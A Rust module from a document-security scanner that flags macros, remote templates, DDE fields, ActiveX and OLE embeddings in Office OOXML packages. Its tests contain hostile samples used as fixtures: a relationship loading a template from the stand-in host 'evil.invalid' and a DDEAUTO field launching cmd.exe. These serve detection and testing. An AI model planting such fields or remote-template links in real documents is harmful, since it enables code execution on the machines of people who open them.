//! OOXML analyzer (spec 002 §5.9): macros (`vbaProject.bin`), remote
//! templates/objects in relationships, DDE fields, ActiveX, and OLE
//! embeddings. Parts are read in memory under LIM-009; nothing is extracted.

use std::io::{Read, Seek};
use std::sync::LazyLock;

use regex::Regex;

use crate::analyze::document::{Collector, DocumentAnalysis, Rule, merge};
use crate::analyze::ole;
use crate::config::ArchiveConfig;
use crate::domain::{Category, CheckStatus, Confidence, Limitation, Severity};

/// Largest XML part read.
pub const MAX_PART_BYTES: u64 = 8 * 1024 * 1024;

const EXTERNAL_RELATIONSHIP: Rule = Rule {
    key: "document:ooxml.external_relationship",
    title: "Document loads a remote template or object",
    description: "A relationship with TargetMode=External points an attached template, OLE object, frame, or subdocument at an outside location, which Office may fetch when the document opens.",
    severity: Severity::Medium,
    confidence: Confidence::Medium,
    category: Category::Heuristic,
};
const DDE_FIELD: Rule = Rule {
    key: "document:ooxml.dde_field",
    title: "Document contains a DDE field",
    description: "A DDE or DDEAUTO field instruction can ask Office to start another program.",
    severity: Severity::Medium,
    confidence: Confidence::Medium,
    category: Category::Heuristic,
};
const ACTIVEX: Rule = Rule {
    key: "document:ooxml.activex",
    title: "Document contains ActiveX controls",
    description: "The package includes parts under an activeX folder.",
    severity: Severity::Low,
    confidence: Confidence::High,
    category: Category::Heuristic,
};
const OLE_EMBEDDING: Rule = Rule {
    key: "document:ooxml.ole_embedding",
    title: "Document embeds OLE objects",
    description: "The package includes oleObject parts under an embeddings folder.",
    severity: Severity::Low,
    confidence: Confidence::High,
    category: Category::Heuristic,
};

static RELATIONSHIP: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?s)<(?:\w+:)?Relationship\b[^>]*>").expect("static regex"));
static ATTRIBUTE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"\b(Type|Target|TargetMode)\s*=\s*(?:"([^"]*)"|'([^']*)')"#).expect("static regex")
});
static DDE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r#"(?i)(?:instrText[^>]*>|\binstr\s*=\s*["'])\s*(DDE(?:AUTO)?\b[^<"']{0,200})"#)
        .expect("static regex")
});

const REMOTE_TYPES: [&str; 4] = ["/attachedTemplate", "/oleObject", "/frame", "/subDocument"];

/// True when the archive listing looks like an OOXML package.
pub fn is_ooxml(entry_names: &[String]) -> bool {
    entry_names.iter().any(|name| name == "[Content_Types].xml")
}

fn base_name(name: &str) -> &str {
    name.rsplit('/').next().unwrap_or(name)
}

fn scan_relationships(collector: &mut Collector, part: &str, text: &str) {
    for element in RELATIONSHIP.find_iter(text) {
        let mut kind = "";
        let mut target = "";
        let mut external = false;
        for caps in ATTRIBUTE.captures_iter(element.as_str()) {
            let value = caps
                .get(2)
                .or_else(|| caps.get(3))
                .map_or("", |m| m.as_str());
            match &caps[1] {
                "Type" => kind = value,
                "Target" => target = value,
                "TargetMode" => external = value.eq_ignore_ascii_case("External"),
                _ => {}
            }
        }
        if external && REMOTE_TYPES.iter().any(|suffix| kind.ends_with(suffix)) {
            let short = kind.rsplit('/').next().unwrap_or(kind);
            collector.hit(
                EXTERNAL_RELATIONSHIP,
                "relationship",
                &format!("{part}: {short} -> {target}"),
                None,
            );
        }
    }
}

/// Analyzes an OOXML package. `budget` bounds the bytes read from parts
/// (LIM-002).
pub fn analyze_ooxml<R: Read + Seek>(
    reader: R,
    archive: &ArchiveConfig,
    budget: u64,
    max_evidence_bytes: usize,
) -> DocumentAnalysis {
    let mut collector = Collector::new("ooxml", max_evidence_bytes);
    let mut limitations = Vec::new();
    let mut zip = match ::zip::ZipArchive::new(reader) {
        Ok(zip) => zip,
        Err(err) => {
            return DocumentAnalysis {
                findings: Vec::new(),
                limitations: vec![Limitation::new(
                    "FORMAT_MALFORMED",
                    format!("FORMAT_MALFORMED: OOXML package unreadable ({err})"),
                )],
                status: CheckStatus::Error,
                detail: Some("OOXML package unreadable".to_string()),
            };
        }
    };
    let count = zip.len().min(archive.max_entries);
    let mut spent = 0u64;
    let mut skipped: Vec<String> = Vec::new();
    for index in 0..count {
        let Ok(entry) = zip.by_index(index) else {
            continue;
        };
        if entry.is_dir() || entry.encrypted() {
            continue;
        }
        let name = crate::security::sanitize_inline(&String::from_utf8_lossy(entry.name_raw()));
        let lower = name.to_ascii_lowercase();
        if lower.contains("activex/") {
            collector.hit(ACTIVEX, "package part", &name, None);
        }
        if lower.contains("embeddings/") && base_name(&lower).starts_with("oleobject") {
            collector.hit(OLE_EMBEDDING, "package part", &name, None);
        }
        let is_vba = base_name(&lower) == "vbaproject.bin";
        let is_rels = lower.ends_with(".rels");
        let is_word_xml = lower.starts_with("word/") && lower.ends_with(".xml");
        if !(is_vba || is_rels || is_word_xml) {
            continue;
        }
        let cap = if is_vba {
            archive.max_entry_bytes
        } else {
            MAX_PART_BYTES
        };
        if entry.size() > cap || spent.saturating_add(entry.size()) > budget {
            skipped.push(name);
            continue;
        }
        let mut bytes = Vec::new();
        if entry.take(cap + 1).read_to_end(&mut bytes).is_err() || bytes.len() as u64 > cap {
            skipped.push(name);
            continue;
        }
        spent += bytes.len() as u64;
        if is_vba {
            let scan = ole::scan_ole(&bytes, "ooxml", max_evidence_bytes);
            if scan.malformed.is_some() {
                collector.hit(ole::VBA_MACROS, "package part", &name, None);
                skipped.push(name);
                continue;
            }
            if !scan.collector.has(ole::VBA_MACROS.key) {
                collector.hit(ole::VBA_MACROS, "package part", &name, None);
            }
            merge(&mut collector, scan.collector);
            limitations.extend(scan.limitations);
            continue;
        }
        let text = String::from_utf8_lossy(&bytes);
        if is_rels {
            scan_relationships(&mut collector, &name, &text);
        }
        if is_word_xml {
            for caps in DDE.captures_iter(&text) {
                collector.hit(
                    DDE_FIELD,
                    "field instruction",
                    &format!("{name}: {}", &caps[1]),
                    None,
                );
            }
        }
    }
    if !skipped.is_empty() {
        let shown: Vec<&str> = skipped.iter().take(5).map(String::as_str).collect();
        limitations.push(Limitation::new(
            "OOXML_PART_LIMIT",
            format!(
                "OOXML_PART_LIMIT: {} package part(s) were not inspected ({})",
                skipped.len(),
                shown.join(", ")
            ),
        ));
    }
    DocumentAnalysis {
        findings: collector.into_findings(),
        limitations,
        status: CheckStatus::Ok,
        detail: None,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn relationships_report_only_remote_templates_and_objects() {
        let mut collector = Collector::new("ooxml", 2048);
        let rels = r#"<Relationships>
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://example.invalid/" TargetMode="External"/>
<Relationship Id="rId2" TargetMode='External' Target="http://evil.invalid/t.dotm" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate"/>
<Relationship Id="rId3" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject" Target="embeddings/oleObject1.bin"/>
</Relationships>"#;
        scan_relationships(&mut collector, "word/_rels/settings.xml.rels", rels);
        let findings = collector.into_findings();
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].evidence.len(), 1);
        assert!(
            findings[0].evidence[0]
                .value
                .contains("attachedTemplate -> http://evil.invalid/t.dotm")
        );
    }

    #[test]
    fn dde_field_pattern() {
        let xml = r#"<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc" </w:instrText></w:r><w:fldSimple w:instr="DDE x y"/>"#;
        let hits: Vec<String> = DDE.captures_iter(xml).map(|c| c[1].to_string()).collect();
        assert_eq!(hits.len(), 2);
        assert!(hits[0].starts_with("DDEAUTO"));
        assert!(!DDE.is_match("<w:t>The DDE protocol</w:t>"));
    }
}
